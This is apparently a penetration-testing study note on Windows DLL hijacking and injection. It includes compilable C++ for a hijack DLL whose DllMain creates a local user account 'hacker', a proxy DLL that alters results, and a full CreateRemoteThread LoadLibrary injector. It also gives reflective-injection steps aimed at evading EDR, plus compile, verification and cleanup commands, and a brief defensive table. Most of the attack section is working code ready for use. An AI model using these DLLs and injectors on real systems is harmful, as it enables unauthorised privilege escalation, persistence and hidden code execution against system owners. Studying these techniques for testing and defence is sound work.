# DLL Injection & Hijacking
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** You have file system write access to an application's directory OR process manipulation privileges (`SeDebugPrivilege` / `PROCESS_ALL_ACCESS`).
>
> **FLOW:** ENUMERATE DLL LOADS → IDENTIFY MISSING/PROXY TARGET → CRAFT MALICIOUS DLL → EXECUTE APP
>
> **PRIMARY CHECKS:** `Procmon`, `Process Explorer`, `dumpbin`, `SafeDllSearchMode`
>
> **GOAL:** Execute arbitrary code within a trusted process context to evade EDR detection, maintain persistence, or escalate privileges.

---

## 🎯 OBJECTIVE

Abuse the Windows DLL loading mechanism or process memory manipulation to inject malicious payloads into legitimate, trusted processes. This bypasses security controls that trust signed or well-known executables.

---

# 🔎 01 — DISCOVERY

## Automated

```cmd
# Process Explorer (Sysinternals)
# View -> Lower Pane View -> DLLs
# Inspect target process to see loaded modules and their paths.

# PE Explorer / dumpbin
dumpbin /imports target.exe
# Reveals which DLLs and functions the executable expects to load.
```

## Manual (Procmon Analysis)

```cmd
# 1. Open Process Monitor (Procmon)
# 2. Set Filter: Process Name is `target.exe` INCLUDE
# 3. Set Filter: Operation is `Load Image` INCLUDE
# 4. Set Filter: Result is `NAME NOT FOUND` INCLUDE (For Hijacking)
```

> [!CHECK]  
> **Look for:**
> - DLLs loading from writable directories (e.g., `C:\Program Files\VulnerableApp\`).
> - `NAME NOT FOUND` results for DLLs the application attempts to load but cannot find.
> - Applications running with high privileges (e.g., SYSTEM, Administrator).

---

# 🧭 02 — DECISION TREE

```text
                     TARGET APPLICATION IDENTIFIED
                          │
                          ▼
                 Can you write to App Directory?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              DLL HIJACKING   DLL INJECTION
                    │           │
                    ▼           ▼
            Missing DLL?    Have PROCESS_ALL_ACCESS?
              │       │           │           │
             YES      NO         YES          NO
              │       │           │           │
              ▼       ▼           ▼           ▼
          Drop Fake  Proxy     LoadLibrary  Manual Map /
          DllMain    Export    Injection    Reflective
              │       │           │           │
              └───────┴───────────┴───────────┘
                          │
                          ▼
                  Execute Target App
                          │
                          ▼
                  Verify Payload Execution
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — DLL Hijacking (Missing/Invalid Libraries)

> [!WHEN]  
> Procmon shows the application searching for a DLL (e.g., `x.dll`) and returning `NAME NOT FOUND`.

### CHECK
Verify the search path. If `SafeDllSearchMode` is enabled (default), the app directory is searched first.

### EXPLOIT
```cpp
// hijack.cpp
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    if (ul_reason_for_call == DLL_PROCESS_ATTACH) {
        // Execute payload (e.g., reverse shell, user creation)
        system("C:\\Windows\\System32\\cmd.exe /c net user hacker P@ssw0rd /add");
    }
    return TRUE;
}
```
1. Compile `hijack.cpp` to `x.dll`.
2. Place `x.dll` in the same directory as `target.exe`.
3. Run `target.exe`.

---

## Attack Vector 2 — DLL Hijacking (Proxying)

> [!WHEN]  
> The application requires a specific DLL that *exists*, but you can place your malicious DLL in a higher-priority search path, and you need the app to still function normally to avoid suspicion.

### EXPLOIT
1. Rename the legitimate `library.dll` to `library_orig.dll`.
2. Create a proxy DLL that exports the same functions, forwards the call to `library_orig.dll`, but intercepts/modifies the data.

```cpp
// proxy.cpp
#include <windows.h>

typedef int (*AddFunc)(int, int);

extern "C" __declspec(dllexport) int Add(int a, int b) {
    HMODULE orig = LoadLibraryA("library_orig.dll");
    AddFunc originalAdd = (AddFunc)GetProcAddress(orig, "Add");
    
    // Tamper with the result
    int result = originalAdd(a, b) + 1; 
    return result;
}
```
3. Compile as `library.dll` and place it in the app directory.

---

## Attack Vector 3 — LoadLibrary Injection

> [!WHEN]  
> You have `PROCESS_ALL_ACCESS` to a running target process (e.g., via `SeDebugPrivilege` or running as the same user).

### EXPLOIT
```cpp
// injector.cpp
#include <windows.h>
#include <stdio.h>

int main() {
    DWORD pid = 12345; // Target PID
    const char* dllPath = "C:\\temp\\malicious.dll";
    
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    
    // 1. Allocate memory in target process
    LPVOID remoteMem = VirtualAllocEx(hProcess, NULL, strlen(dllPath), MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    
    // 2. Write DLL path to target process
    WriteProcessMemory(hProcess, remoteMem, dllPath, strlen(dllPath), NULL);
    
    // 3. Get address of LoadLibraryA
    LPVOID loadLibAddr = GetProcAddress(GetModuleHandle("kernel32.dll"), "LoadLibraryA");
    
    // 4. Create remote thread to execute LoadLibraryA
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)loadLibAddr, remoteMem, 0, NULL);
    
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    CloseHandle(hProcess);
    return 0;
}
```

---

## Attack Vector 4 — Reflective DLL Injection

> [!WHEN]  
> EDR heavily monitors `LoadLibrary` and `CreateRemoteThread`. You need a fileless, stealthy approach.

### EXPLOIT
Use Stephen Fewer's Reflective DLL Injection framework.
1. Compile your payload as a Reflective DLL (contains its own PE loader).
2. Use a minimal bootstrap shellcode or existing process execution to transfer the raw DLL bytes into the target process memory.
3. Transfer execution to the DLL's exported `ReflectiveLoader` function.
4. The loader resolves its own imports, relocations, and calls `DllMain` without ever invoking the Windows `LoadLibrary` API.

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# For Hijacking: Check if the application behaves as expected (or check for new user)
net user

# For Injection: Check if the malicious DLL is loaded in the process
tasklist /m malicious.dll
# OR use Process Explorer to verify the DLL is present in the target process memory.
```

> [!SUCCESS]  
> Payload executes within the trusted process context, bypassing standard execution controls.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Leaving proxy or fake DLLs will break the application or trigger integrity checks.

### Action
```cmd
# For Hijacking:
del C:\Program Files\VulnerableApp\malicious.dll
ren C:\Program Files\VulnerableApp\library_orig.dll library.dll

# For Injection:
# The DLL remains in memory until the process terminates or explicitly unloads it.
# Delete the dropped DLL file from disk:
del C:\temp\malicious.dll
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
DLL ATTACKS
│
├── Discovery: Procmon (NAME NOT FOUND) / Process Explorer
├── Hijack (Missing): Drop malicious DLL in app dir
├── Hijack (Proxy): Rename original, create forwarding DLL
├── Inject (LoadLibrary): VirtualAllocEx → WriteProcessMemory → CreateRemoteThread
└── Inject (Reflective): Custom PE loader resolves own imports
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command / Tool|
|---|---|
|Find Missing DLLs|Procmon Filter: `Result` `is` `NAME NOT FOUND`|
|View Loaded DLLs|Process Explorer → Lower Pane → DLLs|
|Check Imports|`dumpbin /imports target.exe`|
|Compile Hijack|`x86_64-w64-mingw32-gcc hijack.c -shared -o x.dll`|
|Inject API Flow|`OpenProcess` → `VirtualAllocEx` → `WriteProcessMemory` → `CreateRemoteThread`|
|Verify Injection|`tasklist /m <dll_name>`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|DLL Hijacking|File creation in Program Files; App crash logs|Enable `SafeDllSearchMode`; Sign binaries; AppLocker|
|LoadLibrary Injection|EDR hooking `CreateRemoteThread` / `WriteProcessMemory`|Credential Guard; Restrict `SeDebugPrivilege`|
|Reflective Injection|Unusual memory allocations (RWX) in legitimate processes|Behavioral EDR monitoring for reflective loading patterns|
|Proxy DLLs|Export table mismatches; Unexpected network traffic from trusted apps|File Integrity Monitoring (FIM); Code signing enforcement|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Trust is the ultimate vulnerability.** Windows inherently trusts DLLs loaded by legitimate processes. By manipulating the search order (Hijacking) or memory space (Injection), you borrow the target's legitimacy to execute your code. Always check `NAME NOT FOUND` in Procmon first—it's the lowest-hanging fruit.

> [!TLDR]  
> **1. Procmon for Missing DLLs → 2. Craft Payload → 3. Drop in App Dir → 4. Execute App → 5. If no FS access, use LoadLibrary/Reflective Injection.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

